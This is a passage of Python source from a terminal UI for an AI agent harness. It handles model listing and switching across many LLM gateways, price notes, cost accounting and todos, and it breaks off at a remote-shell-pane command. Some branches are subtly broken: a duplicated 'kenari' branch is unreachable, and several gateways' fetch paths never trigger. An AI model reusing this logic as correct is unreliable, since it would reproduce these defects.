                or resp_catalog or nm_catalog or cl_catalog or kn_catalog or ah_catalog
                or bp_catalog or ic_catalog or inf_catalog or nv_catalog
                or mm_catalog or co_catalog or ix_catalog or ib_catalog
                or dc_catalog or dp_catalog or sb_catalog or ns_catalog
                or pt_catalog or ar_catalog)
            for m in order:
                mark = "◉" if m == self.cfg.model else "○"
                style = f"bold {p.accent}" if m == self.cfg.model else p.primary
                # AntSeed's list is of *models*, but what is typed is a pinned
                # id. Show the pin for the free ones, since that is the string
                # that works — the bare name 502s against the trust floor.
                shown = m
                if active == "antseed" and as_catalog:
                    for _m in as_catalog:
                        if _m.id == m and _m.free:
                            shown = _m.pin() or m
                            break
                # Pad to a column, but never truncate: the id is what the
                # operator retypes into `/model <name>`, so cutting it short
                # would hand them a name that does not exist. An id longer than
                # the column wraps its note to the next line instead of running
                # into it — `nemotron-3-ultra-550b-a55b:free` and its price
                # rendered as `…:free$0.00/$0.00` before this.
                t.append(f"  {mark} {shown}", style=style)
                if len(shown) <= _MODEL_COL:
                    t.append(" " * (_MODEL_COL - len(shown) + 1))
                else:
                    t.append("\n    ")
                note = self._model_note(
                    m, th_catalog, as_catalog=as_catalog,
                    uno_catalog=uno_catalog, bp_catalog=bp_catalog,
                    ic_catalog=ic_catalog, inf_catalog=inf_catalog,
                    nv_catalog=nv_catalog, mm_catalog=mm_catalog,
                    co_catalog=co_catalog, ix_catalog=ix_catalog,
                    ib_catalog=ib_catalog, unr_catalog=unr_catalog,
                    resp_catalog=resp_catalog, nm_catalog=nm_catalog,
                    cl_catalog=cl_catalog, kn_catalog=kn_catalog,
                    dc_catalog=dc_catalog, dp_catalog=dp_catalog,
                    sb_catalog=sb_catalog, ns_catalog=ns_catalog,
                    pr_catalog=pt_catalog, ar_catalog=ar_catalog)
                t.append(note + "\n", style=p.dim)
            t.append("\n  usage: /model <name>\n", style=p.dim)
            # Say how current the list is, not merely that one exists. A cache
            # filled at startup and a cache filled a second ago read identically
            # in the transcript, and only one of them is worth trusting — so
            # each of these names the age and its refresh command. The age is
            # read from the module rather than assumed from the list being
            # non-empty, which is what let a three-hour-old catalog be called
            # "live".
            if active == "antseed":
                t.append(
                    f"  catalog {_catalog_clause(as_mod.catalog_age(), as_mod.CACHE_TTL)}"
                    " — /antseed-models shows the free\nones and the seller to "
                    "pin; pinning is what makes a free model actually route\n",
                    style=p.dim)
            elif active == "tokenharbour":
                t.append(
                    f"  catalog {_catalog_clause(th_mod.catalog_age(), th_mod.CACHE_TTL)}"
                    " — /tokenharbour-models refetches it\n", style=p.dim)
            elif active == "unorouter":
                t.append(
                    f"  catalog {_catalog_clause(uno_mod.catalog_age(), uno_mod.CACHE_TTL)}"
                    " — /unorouter-models shows the free\nones; free models are "
                    "listed first, and a paid one is priced by estimate\n",
                    style=p.dim)
            elif active == "respan":
                t.append(
                    f"  catalog {_catalog_clause(rp_mod.catalog_age(), rp_mod.CACHE_TTL)}"
                    " — only models priced 0 in and 0 out are offered, so\n"
                    "  /model cannot land on a paid id. The catalogue is public; "
                    "a key is\n  needed to send, and a fresh account still "
                    "answers $0 models with\n  401 activation_required until "
                    "credits or a BYOK key are added\n",
                    style=p.dim)
            elif active == "numes":
                t.append(
                    f"  catalog {_catalog_clause(nm_mod.catalog_age(), nm_mod.CACHE_TTL)}"
                    " — only models with prompt AND completion priced at $0\n"
                    "  are offered; a paid id cannot be selected. The catalogue "
                    "is key-gated.\n  Key currency is USD or BTC and cannot be "
                    "changed after creation\n",
                    style=p.dim)
            elif active == "kenari":
                t.append(
                    f"  catalog {_catalog_clause(kn_mod.catalog_age(), kn_mod.CACHE_TTL)}"
                    " — only models with pricing.free true AND openai-chat are "
                    "offered;\n  paid ids cannot be selected. The catalogue is "
                    "public; a key is needed\n  to send. Free models are RPM "
                    "limited (429 free_quota_rpm)\n",
                    style=p.dim)
            elif active == "kenari":
                t.append(
                    f"  catalog {_catalog_clause(dp_mod.catalog_age(), dp_mod.CACHE_TTL)}"
                    " — every chat model the endpoint serves is offered, and the\n"
                    "  catalogue publishes a window and a tool flag per entry. It\n"
                    "  publishes no price: Token Factory is free at launch, then\n"
                    "  billed per 1M tokens, so /model reads free (launch) rather\n"
                    "  than a figure nothing here can know. The catalogue is\n"
                    "  key-gated, so /dashpacket-models needs the key first\n",
                    style=p.dim)
            elif active == "crownllm":
                t.append(
                    f"  catalog {_catalog_clause(cl_mod.catalog_age(), cl_mod.CACHE_TTL)}"
                    " — only ids ending in :free are offered; the two paid ids "
                    "in\n  the catalogue cannot be selected. The catalogue is "
                    "public, so\n  /crownllm-models works before a key exists. "
                    "Individual free models\n  can return provider 503s — try "
                    "another if one is down\n",
                    style=p.dim)
            elif active == "aihubmix":
                t.append(
                    f"  catalog {_catalog_clause(ah_mod.catalog_age(), ah_mod.CACHE_TTL)}"
                    " — /aihubmix-models shows the free\nones; free models are "
                    "listed first. Free means priced 0/0, which is\n"
                    "  narrower than the -free suffix suggests\n",
                    style=p.dim)
            elif active == "beatapi":
                t.append(
                    f"  catalog {_catalog_clause(bp_mod.catalog_age(), bp_mod.CACHE_TTL)}"
                    " — /beatapi-models shows the free\nones; free models are "
                    "listed first. The free ids are\n"
                    "  limited-time and rate limited — they move\n",
                    style=p.dim)
            elif active == "iteracompute":
                t.append(
                    f"  catalog {_catalog_clause(ic_mod.catalog_age(), ic_mod.CACHE_TTL)}"
                    " — /iteracompute-models shows the\nfree ones; free models "
                    "are listed first. The free tier is\n"
                    "  a monthly token allowance on one model\n",
                    style=p.dim)
            elif active == "infronai":
                t.append(
                    f"  catalog {_catalog_clause(inf_mod.catalog_age(), inf_mod.CACHE_TTL)}"
                    " — /infronai-models shows the\nfree ones; free models are "
                    "listed first. Free means priced 0/0 or a\n"
                    "  :free suffix, and a free account still needs a $5 "
                    "balance\n",
                    style=p.dim)
            elif active == "nvidia":
                t.append(
                    f"  catalog {_catalog_clause(nv_mod.catalog_age(), nv_mod.CACHE_TTL)}"
                    " — /nvidia-models shows the\nchat models; free means the "
                    "developer tier, not a per-model\n"
                    "  price. The catalog lists more than the account can call\n",
                    style=p.dim)
            elif active == "inferx":
                t.append(
                    f"  catalog {_catalog_clause(ix_mod.catalog_age(), ix_mod.CACHE_TTL)}"
                    " — /inferx-models shows the\nchat models; free means the "
                    "key's tenant allowance, not a per-model\n"
                    "  price — the catalog publishes none\n",
                    style=p.dim)
            elif active == "inferbase":
                t.append(
                    f"  catalog {_catalog_clause(ib_mod.catalog_age(), ib_mod.CACHE_TTL)}"
                    " — /inferbase-models shows every\nmodel with its price; "
                    "free means inside the plan's $2.00/1M output\n"
                    "  band, and a model above it answers 402\n",
                    style=p.dim)
            elif active == "moonmath":
                t.append(
                    f"  catalog {_catalog_clause(mm_mod.catalog_age(), mm_mod.CACHE_TTL)}"
                    " — /moonmath-models shows the\nfree ones; free means the "
                    "Free plan's daily allowance, and every model\n"
                    "  still carries a published rate\n",
                    style=p.dim)
            elif active == "coarena":
                t.append(
                    f"  catalog {_catalog_clause(co_mod.catalog_age(), co_mod.CACHE_TTL)}"
                    " — /coarena-models shows the\nfree ones; free means no "
                    "per-token charge, and the account is metered\n"
                    "  against a $5/day allowance instead\n",
                    style=p.dim)
            elif active == "deepai":
                t.append(
                    f"  catalog {_catalog_clause(deepcode_mod.catalog_age(), deepcode_mod.CACHE_TTL)}"
                    " — /deepai-models shows the free\nones; free means unmetered "
                    "(theosPerRequest == 0), paid ids are not offered\n",
                    style=p.dim)
            elif active == "sybil":
                t.append(
                    f"  catalog {_catalog_clause(sb_mod.catalog_age(), sb_mod.CACHE_TTL)}"
                    " — /sybil-models lists every chat model the key can reach, "
                    "all free during the preview\n",
                    style=p.dim)
            elif active == "nousai":
                t.append(
                    f"  catalog {_catalog_clause(ns_mod.catalog_age(), ns_mod.CACHE_TTL)}"
                    " — /nousai-models lists the free chat models; a Discord "
                    "check-in unlocks them for 6 hours\n",
                    style=p.dim)
            elif active == "prismrouter":
                t.append(
                    f"  catalog {_catalog_clause(pt_mod.catalog_age(), pt_mod.CACHE_TTL)}"
                    " — /prismrouter-models lists the whole catalog; every "
                    "model is free\n",
                    style=p.dim)
            elif active == "agentrouter":
                t.append(
                    f"  catalog {_catalog_clause(ar_mod.catalog_age(), ar_mod.CACHE_TTL)}"
                    " — /agentrouter-models shows the whole\npriced catalog and "
                    "the account's balance. There is no free tier: calls are\n"
                    "  paid from a credit balance. Claude and GPT are rationed "
                    "by the day\n  (02:00 and 11:00 UTC) and answer 402 once "
                    "the batch is gone\n",
                    style=p.dim)
            self._chat_pane().write_block(t)
            return
        name = args[0]
        # Every hosted gateway's list is FETCHED, so a cold cache leaves `models`
        # as the Logfare fallback — and the check below would then reject a model
        # the gateway genuinely serves, against a list from a different provider.
        # Fetch it here instead: this is an explicit switch, so one network
        # round-trip is the right price for a correct answer.
        #
        # This branch used to be TokenHarbour's alone, which is exactly how the
        # bug got in: the fix was written for the first gateway that needed it
        # and every gateway added afterwards silently inherited the Logfare list.
        # Measured on OpenRouter — `/model dots-studio/dots-3-note-preview:free`
        # was refused as "not served by openrouter" while it was the first row of
        # `/models openrouter`, and the session was then left on the Logfare
        # default and 402'd on the next turn. A wrong list is worse than no list.
        #
        # OpenRouter needs no credential for this and TokenHarbour does, so the
        # key is optional here rather than required.
        # A pinned id — `<peerId>@<model>` — is accepted by the gateway but is
        # not in the catalog's id list, so it is unwrapped to its model before
        # the membership test. Without this, every free AntSeed model would be
        # refused by the very check that exists to catch typos.
        check_name = name.split("@", 1)[1] if (active == "antseed" and "@" in name) else name
        # Zro accepts its ids bare and `zro/`-prefixed, so a name typed in the
        # spelling the provider's own docs use has to be checked against the
        # catalog's bare ids rather than refused as "not served" for carrying a
        # prefix the gateway ignores.
        if active == "moonmath" and check_name.lower().startswith("zro/"):
            check_name = check_name[4:]
        # The wrong answer was the common case rather than the corner: a model
        # the source serves right now gets refused as "not served" against a
        # hardcoded KNOWN_MODELS fallback when the cache is cold or expired.
        # Measured on this box: `mimo-v2.6-flash` was live, absent from
        # KNOWN_MODELS, and refused.
        #
        # It is also the source the operator is most likely to be on, so the
        # wrong answer was the common case rather than the corner.
        if active in ("tokenharbour", "openrouter", "unorouter", "antseed",
                      "aihubmix", "beatapi", "unrestricted",
                      "respan", "moonmath", "coarena", "iteracompute",
                      "infronai", "nvidia", "inferx", "inferbase", "deepai",
                      "dashpacket", "sybil", "nousai",
                      "prismrouter", "agentrouter") and (
                models is None or check_name not in models):
            fetched = None
            if active == "tokenharbour":
                if th_catalog is None:
                    creds = th_mod.load_credentials()
                    if creds is not None:
                        fetched, _ = th_mod.fetch_models(creds[0])
                else:
                    fetched = list(th_catalog)
            elif active == "openrouter":
                creds = or_mod.load_credentials()
                fetched, _ = or_mod.fetch_models(creds[0] if creds else "")
            elif active == "unorouter":
                # Keyless like OpenRouter's: the catalog is public. Fetched
                # rather than read from the cache when the cache is cold or
                # expired, so a live model is not refused against a stale list.
                if uno_catalog is None:
                    creds = uno_mod.load_credentials()
                    fetched, _ = uno_mod.fetch_models(creds[0] if creds else "")
                else:
                    fetched = list(uno_catalog)
            elif active == "antseed":
                if as_catalog is None:
                    fetched, _ = as_mod.fetch_models()
                else:
                    fetched = list(as_catalog)
            elif active == "unrestricted":
                # Keyless like OpenRouter's and UnoRouter's: /v1/models answers
                # with no credential. Fetched rather than read from the cache
                # when the cache is cold or expired, so a live model is not
                # refused against a stale list.
                #
                # This check matters more here than on any other source: the
                # gateway does NOT refuse an unknown model id — measured, a
                # request for "gpt-4o" answered 200 as qwen3.8-27b-uncensored.
                # So a typo would look like a working switch and quietly run a
                # different model, and this list is the only thing that catches
                # it.
                if unr_catalog is None:
                    creds = unr_mod.load_credentials()
                    fetched, _ = unr_mod.fetch_models(creds[0] if creds else "")
                else:
                    fetched = list(unr_catalog)
            elif active == "respan":
                # The catalogue is public, so this works before a key exists.
                # Only free chat models are fetched: a paid id must be refused
                # here, because `/model` is not allowed to offer one.
                if resp_catalog is None:
                    fetched, _ = rp_mod.free_models()
                else:
                    fetched = list(resp_catalog)
            elif active == "numes":
                # The catalogue is key-gated. A free id is the only thing this
                # source offers, so a paid id is refused here.
                creds = nm_mod.load_credentials()
                if nm_catalog is None:
                    fetched, _ = nm_mod.free_models(creds[0] if creds else None)
                else:
                    fetched = list(nm_catalog)
            elif active == "crownllm":
                if cl_catalog is None:
                    fetched, _ = cl_mod.free_models()
                else:
                    fetched = list(cl_catalog)
            elif active == "kenari":
                if kn_catalog is None:
                    fetched, _ = kn_mod.free_models()
                else:
                    fetched = list(kn_catalog)
            elif active == "dashpacket":
                # Key-gated rather than keyless — the credential is what makes
                # this list exist — and every chat id is offered, tools-capable
                # or not, because the catalogue is honest about the flag and
                # hiding one would leave the operator wondering why a model the
                # provider advertises is missing. Fetched when the cache is cold
                # or expired so a live model is not refused against a stale
                # list.
                if dp_catalog is None:
                    creds = dp_mod.load_credentials()
                    got, _ = dp_mod.free_models(creds[0] if creds else "")
                    fetched = list(got) if got else None
                else:
                    fetched = list(dp_catalog)
            elif active == "sybil":
                # Sybil's catalog is key-gated — the credential is what makes
                # this list exist — and every chat id is offered. Fetched when
                # the cache is cold or expired so a live model is not refused
                # against a stale list.
                if sb_catalog is None:
                    creds = sb_mod.load_credentials()
                    got, _ = sb_mod.fetch_models(creds[0] if creds else "")
                    fetched = [m for m in (got or []) if m.chat] or None
                else:
                    fetched = list(sb_catalog)
            elif active == "nousai":
                # Nousai's catalog is key-gated — the credential is what makes
                # this list exist — and only the free chat ids are offered.
                # Fetched when the cache is cold or expired so a live model is
                # not refused against a stale list.
                if ns_catalog is None:
                    creds = ns_mod.load_credentials()
                    got, _ = ns_mod.fetch_models(creds[0] if creds else "")
                    fetched = [m for m in (got or [])
                               if m.chat and m.free] or None
                else:
                    fetched = [m for m in ns_catalog
                               if m.chat and m.free] or None
            elif active == "prismrouter":
                # Key-gated, and unlike the other gateways every catalog entry
                # is free — image, audio and router aliases included — so all
                # of them are offered rather than filtered to chat.
                if pt_catalog is None:
                    creds = pt_mod.load_credentials()
                    got, _ = pt_mod.fetch_models(creds[0] if creds else "")
                    fetched = list(got) if got else None
                else:
                    fetched = list(pt_catalog)
            elif active == "agentrouter":
                # Keyless: /api/pricing answers 200 with no credential at all,
                # so this works before /agentrouter-api-setup has run. Fetched
                # rather than read from the cache when the cache is cold or
                # expired, so a live model is not refused against a stale list.
                # The key is sent when there is one so the listing matches this
                # account's group — the public catalog is group-filtered.
                if ar_catalog is None:
                    creds = ar_mod.load_credentials()
                    got, _ = ar_mod.fetch_models(creds[0] if creds else "")
                    fetched = [m for m in (got or []) if m.chat] or None
                else:
                    fetched = list(ar_catalog)
            elif active == "aihubmix":
                # Keyless like OpenRouter's and UnoRouter's: /api/v1/models
                # answers with no credential. Fetched rather than read from the
                # cache when the cache is cold or expired, so a live model is
                # not refused against a stale list.
                if ah_catalog is None:
                    creds = ah_mod.load_credentials()
                    fetched, _ = ah_mod.fetch_models(creds[0] if creds else "")
                else:
                    fetched = list(ah_catalog)
            elif active == "beatapi":
                # Keyless like the others: /v1/text/models answers with no
                # credential. Fetched rather than read from the cache when the
                # cache is cold or expired, so a live model is not refused
                # against a stale list.
                if bp_catalog is None:
                    creds = bp_mod.load_credentials()
                    fetched, _ = bp_mod.fetch_models(creds[0] if creds else "")
                else:
                    fetched = list(bp_catalog)
            elif active == "iteracompute":
                # Keyless as well: the Models endpoint is public. Fetched rather
                # than read from the cache when the cache is cold or expired, so
                # a live model is not refused against a stale list.
                if ic_catalog is None:
                    creds = ic_mod.load_credentials()
                    fetched, _ = ic_mod.fetch_models(creds[0] if creds else "")
                else:
                    fetched = list(ic_catalog)
            elif active == "infronai":
                # Keyless too: /v1/models answers with no credential. Fetched
                # rather than read from the cache when the cache is cold or
                # expired, so a live model is not refused against a stale list.
                if inf_catalog is None:
                    creds = inf_mod.load_credentials()
                    fetched, _ = inf_mod.fetch_models(creds[0] if creds else "")
                else:
                    fetched = list(inf_catalog)
            elif active == "nvidia":
                # Keyless as well, and filtered to chat entries: the raw Models
                # route carries embeddings, guards and parsers too, and offering
                # those as model choices would be offering a 400.
                if nv_catalog is None:
                    creds = nv_mod.load_credentials()
                    got, _ = nv_mod.fetch_models(creds[0] if creds else "")
                    fetched = [m for m in (got or []) if m.chat] or None
                else:
                    fetched = list(nv_catalog)
            elif active == "inferx":
                # Key-gated rather than keyless — the credential is what makes
                # this list exist — and filtered to chat entries the same way
                # NVIDIA's is. Fetched when the cache is cold or expired so a
                # live model is not refused against a stale list.
                if ix_catalog is None:
                    creds = ix_mod.load_credentials()
                    got, _ = ix_mod.fetch_models(creds[0] if creds else "")
                    fetched = [m for m in (got or []) if m.chat] or None
                else:
                    fetched = list(ix_catalog)
            elif active == "inferbase":
                # The priced catalog is key-gated and the public id list is
                # not, so the key is sent when there is one and the module
                # falls back to the public list when there is not. Fetched when
                # the cache is cold or expired so a live model is not refused
                # against a stale list.
                if ib_catalog is None:
                    creds = ib_mod.load_credentials()
                    got, _ = ib_mod.fetch_models(creds[0] if creds else "")
                    fetched = [m for m in (got or []) if m.chat] or None
                else:
                    fetched = list(ib_catalog)
            elif active == "moonmath":
                # Keyless and public: /models on the host needs no credential.
                # Fetched when the cache is cold or expired so a live model is
                # not refused against a stale list.
                if mm_catalog is None:
                    got, _ = mm_mod.fetch_models()
                    fetched = [m for m in (got or []) if m.chat] or None
                else:
                    fetched = list(mm_catalog)
            elif active == "coarena":
                # Keyless and public: /api/v1/models answers 200 with no
                # credential (and with a bad one too, measured). Fetched when
                # the cache is cold or expired so a live model is not refused
                # against a stale list — and this list matters more here than
                # on most sources, because the provider switches models off at
                # will: the docs name 22 and the catalog listed 18.
                if co_catalog is None:
                    got, _ = co_mod.fetch_models()
                    fetched = [m for m in (got or []) if m.chat] or None
                else:
                    fetched = list(co_catalog)
            elif active == "deepai":
                # Keyless for browsing: the catalog is public, and the key is
                # sent when there is one so the listing matches this session.
                if dc_catalog is None:
                    creds = deepcode_mod.load_credentials()
                    fetched, _ = deepcode_mod.fetch_models(
                        creds[0] if creds else "")
                else:
                    fetched = list(dc_catalog)
            if fetched is not None:
                if active == "tokenharbour":
                    th_catalog = fetched
                elif active == "antseed":
                    as_catalog = fetched
                elif active == "unorouter":
                    uno_catalog = fetched
                elif active == "unrestricted":
                    unr_catalog = fetched
                elif active == "respan":
                    resp_catalog = fetched
                elif active == "numes":
                    nm_catalog = fetched
                elif active == "crownllm":
                    cl_catalog = fetched
                elif active == "kenari":
                    kn_catalog = fetched
                elif active == "dashpacket":
                    dp_catalog = fetched
                elif active == "sybil":
                    sb_catalog = fetched
                elif active == "nousai":
                    ns_catalog = fetched
                elif active == "prismrouter":
                    pt_catalog = fetched
                elif active == "agentrouter":
                    ar_catalog = fetched
                elif active == "aihubmix":
                    ah_catalog = fetched
                elif active == "beatapi":
                    bp_catalog = fetched
                elif active == "iteracompute":
                    ic_catalog = fetched
                elif active == "infronai":
                    inf_catalog = fetched
                elif active == "nvidia":
                    nv_catalog = fetched
                elif active == "inferx":
                    ix_catalog = fetched
                elif active == "inferbase":
                    ib_catalog = fetched
                elif active == "moonmath":
                    mm_catalog = fetched
                elif active == "coarena":
                    co_catalog = fetched
                elif active == "deepai":
                    dc_catalog = fetched
                models = tuple(m.id for m in fetched)
        # Only police this on a known source. A custom endpoint (ZIMZILLA_NO_PROXY,
        # a direct ANTHROPIC_BASE_URL) has no catalog to check against, and the
        # old behaviour — accept anything — is right there.
        if active and check_name not in models:
            self._sys_line(
                f"{name} is not served by {active} — see /model for the list",
                warn=True,
            )
            return
        # DeepAI Code's upstream answers to the prefix-stripped id
        # (``mimo-2.6-flash``, not ``deepai/mimo-2.6-flash``), so translate
        # through the route's alias map before it goes on the wire.
        if active == "deepai":
            route = sources_mod.direct_route(
                sources_mod.discover().get("deepai"))
            name = route.upstream_model(name) if route else name
        self.cfg.model = name
        self.agent.set_model(name)
        self.query_one(HeaderBar).set_model(self.cfg.display_model)
        self._status_bar().model = self.cfg.display_model
        self._status_bar().render_bar()
        # Remember the choice when it is an AntSeed pin. Nothing else in the
        # TUI persists a model, because every other source's model name is a
        # plain string the catalog can hand back — but an AntSeed free model is
        # reached only through `<peerId>@<model>`, and a pin is not in the
        # catalog's id list. Without this the choice dies with the session and
        # the next launch lands back on a paid name and 402s, which is the
        # failure `/antseed-models` exists to avoid. Only saved when the peer
        # is actually pinned; a bare model name is not a preference.
        if active == "antseed" and "@" in name:
            peer, _, model = name.partition("@")
            if peer and model:
                as_mod.save_pin(model, peer)
        self._sys_line(f"model switched to {name}", ok=True)

    def _model_display_order(self, models, catalog) -> list[str]:
        """The /model list, free models first.

        Only the sources with a priced catalog have a free tier, and only their
        catalogs can tell free from paid — so the caller passes whichever one is
        live. That is the hosted gateways and IteraCompute, whose local proxy
        fronts a free Qwen tier. For every other source the catalog is None and
        this is the declared order unchanged, so the sort never reorders a list
        it has no prices for, which would look like a bug in Logfare's catalog.
        """
        ids = list(models)
        if not catalog:
            return ids
        free = {m.id for m in catalog if m.free}
        if not free:
            return ids
        # Stable: free models keep catalog order, then the rest keep theirs.
        # The current model is pinned to the top so it is never scrolled off.
        head = [m for m in ids if m == self.cfg.model]
        frees = [m for m in ids if m in free and m != self.cfg.model]
        rest = [m for m in ids if m not in free and m != self.cfg.model]
        return head + frees + rest

    def _model_note(self, name: str, catalog,
                    as_catalog=None, uno_catalog=None, bp_catalog=None,
                    ic_catalog=None, inf_catalog=None,
                    nv_catalog=None, mm_catalog=None, co_catalog=None,
                    ix_catalog=None, ib_catalog=None,
                    unr_catalog=None, resp_catalog=None,
                    nm_catalog=None, cl_catalog=None, kn_catalog=None,
                    dc_catalog=None, dp_catalog=None,
                    sb_catalog=None, ns_catalog=None,
                    pr_catalog=None, ar_catalog=None) -> str:
        """The price/context note beside a model in /model.

        TokenHarbour's catalog is authoritative for its own models — it is the
        gateway's own price, not this harness's estimate — so it wins when
        present. Everywhere else the local estimate table answers, as before.

        AntSeed's catalog is read last and is the only one that answers for a
        *pinned* id as well as a bare one, since the name on screen is
        ``<peerId>@<model>`` for a free model.

        UnoRouter's answers only for its free tier — its paid entries publish
        credit ratios, not rates, so they fall through to the estimate table
        rather than being converted into a dollar figure it never stated. Its
        note also carries the upstream channel count, which is the figure that
        decides whether the model answers at all: a free model with one channel
        behind it rate limits, and no price is worth knowing about a model that
        will not reply.
        """
        live = th_mod.price_for(name, catalog)
        if live is None:
            live = as_mod.price_for(name, as_catalog)
        if live is None:
            live = uno_mod.price_for(name, uno_catalog)
        if live is None:
            live = bp_mod.price_for(name, bp_catalog)
        if live is None:
            live = ic_mod.price_for(name, ic_catalog)
        if live is None:
            live = inf_mod.price_for(name, inf_catalog)
        if live is None:
            live = nv_mod.price_for(name, nv_catalog)
        if live is None:
            live = mm_mod.price_for(name, mm_catalog)
        if live is None:
            live = co_mod.price_for(name, co_catalog)
        if live is None:
            live = ix_mod.price_for(name, ix_catalog)
        if live is None:
            live = ib_mod.price_for(name, ib_catalog)
        if live is None:
            live = kn_mod.price_for(name, kn_catalog)
        if live is None:
            live = cl_mod.price_for(name, cl_catalog)
        if live is None:
            live = nm_mod.price_for(name, nm_catalog)
        if live is None:
            live = rp_mod.price_for(name, resp_catalog)
        if live is None:
            # AgentRouter publishes a real ratio per model, which the module
            # works out in dollars per million tokens — so this is an exact
            # rate rather than an estimate, and it is checked before the
            # estimate table below, which would bill every one of these ids at
            # DEFAULT_PRICE ($1/$3). Measured: deepseek-v4.1-flash is $8/$32
            # and gpt-6.3-astra is $2/$2, so the estimate is wrong in both
            # directions at once.
            live = ar_mod.price_for(name, ar_catalog)
        if live is None:
            # unrestricted.sh publishes real dollars per million tokens, so this
            # is an exact rate rather than an estimate — and it is checked
            # before the estimate table below, which would bill every one of
            # these ids at DEFAULT_PRICE ($1/$3). Measured: qwen is $0.50/$1.00
            # and deepseek is $0.00/$0.00, so the estimate is wrong in both
            # directions at once.
            live = unr_mod.price_for(name, unr_catalog)
        if live is None:
            # DeepAI Code's free models are unmetered — priced at $0/$0 — and
            # the paid ones are not offered by /model, so every catalog entry
            # reads as free rather than billing at DEFAULT_PRICE.
            live = deepcode_mod.price_for(name, dc_catalog)
        if live is not None:
            pin, pout = live
            note = "free" if (pin == 0.0 and pout == 0.0) \
                else f"${pin:g}/${pout:g} per Mtok"
            return note + self._uno_upstream_clause(name, uno_catalog)
        if nv_mod.is_nvidia(self.cfg.base_url):
            # The catalog is cold, but the tier is not a guess: NVIDIA's hosted
            # catalog draws on the account's developer allowance and publishes
            # no per-model price. Falling through to the estimate table would
            # print $1.00/$3.00 beside a model that costs nothing.
            return "free (dev tier)"
        if dp_mod.is_dashpacket(self.cfg.base_url):
            # The catalogue publishes no price on any entry, and the provider's
            # own page says Token Factory is free at launch, then billed per 1M
            # tokens without publishing the rate. So the estimate table would be
            # printing a figure nothing here can know. A catalogue entry reads
            # "free (launch)"; an id the catalogue does not know reads
            # "unpriced" rather than a guess.
            found = dp_mod.model_for(name, dp_catalog)
            if found is not None:
                return "free (launch)" if found.tools else "free (launch) · no tools"
            return "unpriced"
        if sb_mod.is_sybil(self.cfg.base_url):
            # Sybil is free during the preview — the catalog publishes no price
            # at all, so the estimate table would be printing a figure nothing
            # here can know. A catalogue entry reads "free (preview)"; an id the
            # catalogue does not know reads "unpriced" rather than a guess.
            found = sb_mod.model_for(name, sb_catalog)
            if found is not None:
                return "free (preview)"
            return "unpriced"
        if ns_mod.is_nousai(self.cfg.base_url):
            # Nousai's free models are the only ones offered — the catalog
            # publishes no price at all, so the estimate table would bill a free
            # model at DEFAULT_PRICE. A catalogue entry reads "free"; a declared
            # `-free` id reads "free" even before the catalog is fetched, while
            # an id the catalogue does not know reads "unpriced" rather than a
            # guess.
            found = ns_mod.model_for(name, ns_catalog)
            if found is not None:
                return "free" if found.free else "unpriced"
            if ns_catalog is None and name.endswith("-free"):
                return "free"
            return "unpriced"
        if pt_mod.is_prismrouter(self.cfg.base_url):
            # Every catalog entry on PrismRouter is free, whatever reference
            # pricing the upstream metadata carries. A known id — or one of
            # the declared fallback ids while the catalog is cold — reads
            # "free"; an unknown one reads "unpriced" rather than a guess.
            if pr_catalog is None or pt_mod.model_for(name, pr_catalog) is not None:
                return "free"
            return "unpriced"
        if ix_mod.is_inferx(self.cfg.base_url):
            # Same reasoning as the NVIDIA branch above: the call is covered by
            # the key's tenant allowance rather than billed per token, and the
            # catalog publishes no rate at all, so the estimate table would be
            # printing a figure nothing here can know.
            return "free (tenant quota)"
        if co_mod.is_coarena(self.cfg.base_url):
            # The catalog prices every listed model at $0 in and $0 out, and
            # the account is metered against a daily allowance instead — so
            # "free" is the true per-token answer warm or cold. Falling through
            # to the estimate table would print $1.00/$3.00 beside a model that
            # costs nothing per token.
            return "free (daily allowance)"
        if ib_mod.is_inferbase(self.cfg.base_url):
            # Not the NVIDIA case: this catalog DOES publish a rate, so a warm
            # cache prices a model exactly. A cold one cannot, and the estimate
            # table has never heard of ``auto`` — so the honest answer is the
            # plan, which is what covers the default model by construction.
            return "free plan (auto routes within the band)"
        pin, pout = price_for(name)
        note = f"${pin:.2f}/${pout:.2f} per Mtok"
        return note

    def _uno_upstream_clause(self, name: str, uno_catalog) -> str:
        """``"  ·  1 upstream"`` for a UnoRouter model, or ``""``.

        A plain string rather than a coloured segment, because ``_model_note``
        returns one string that the caller renders in a single dim style — the
        colour lives in the ``/models`` list, where the row is built from parts.
        The count is the load-bearing half anyway: it is what the operator acts
        on, and it survives being printed without its colour.

        Empty whenever the catalog is absent or has no entry for *name* — the
        same silence ``Model.upstream_note`` keeps for an unread channel list.
        """
        if not uno_catalog:
            return ""
        for m in uno_catalog:
            if m.id == name:
                note = getattr(m, "upstream_note", "")
                return f"  ·  {note}" if note else ""
        return ""

    def _cmd_cost(self, args=None) -> None:
        p = self.palette
        a = self.agent
        # The catalog's rate, when the active source publishes one, so the
        # accounting matches the note beside the model in /model. A gateway's
        # own free model would otherwise be billed at DEFAULT_PRICE here while
        # /model called it free — the same discrepancy `Agent._prices` exists to
        # avoid in the per-turn figures.
        found = sources_mod.catalog_price_for(self.cfg.base_url, self.cfg.model)
        pin, pout = found if found is not None else price_for(self.cfg.model)
        t = Text()
        t.append("  SESSION ACCOUNTING\n\n", style=f"bold {p.accent}")
        for label, value in [
            ("model", self.cfg.display_model),
            ("turns", str(a.turn_count)),
            ("input tokens", f"{a.session_input_tokens:,}"),
            ("output tokens", f"{a.session_output_tokens:,}"),
            ("rate (in/out)", f"${pin:.2f} / ${pout:.2f} per Mtok"),
            ("last turn", f"${a.last_turn_cost:.4f}"),
        ]:
            t.append(f"  {label:<18}", style=p.dim)
            t.append(value + "\n", style=p.primary)
        t.append(f"  {'session total':<18}", style=p.dim)
        t.append(f"${a.session_cost:.4f}\n", style=f"bold {p.accent}")
        self._chat_pane().write_block(t)

    def _cmd_todos(self, args=None) -> None:
        """Show the model's todo list — what it is working on and what is done."""
        p = self.palette
        a = self.agent
        t = Text()
        t.append("  TODOS\n\n", style=f"bold {p.accent}")
        if not a.todos:
            t.append("  (none)\n", style=p.dim)
        else:
            for item in a.todos:
                mark = "✔" if item.get("status") == "done" else "○"
                style = p.accent if item.get("status") == "done" else p.primary
                t.append(f"  {mark} ", style=style)
                t.append(f"[{item.get('id', '?')}] ", style=f"bold {p.dim}")
                t.append(item.get("todo", ""), style=style)
                if item.get("note"):
                    t.append(f" — {item['note']}", style=p.dim)
                t.append("\n")
        self._chat_pane().write_block(t)

    def _cmd_rce(self, args=None) -> None:
        """Show or toggle the remote shell pane.

        ``/rce`` toggles it; ``/rce sessions`` lists the live ones. The pane
        itself is opened for you the moment a session exists — this command is
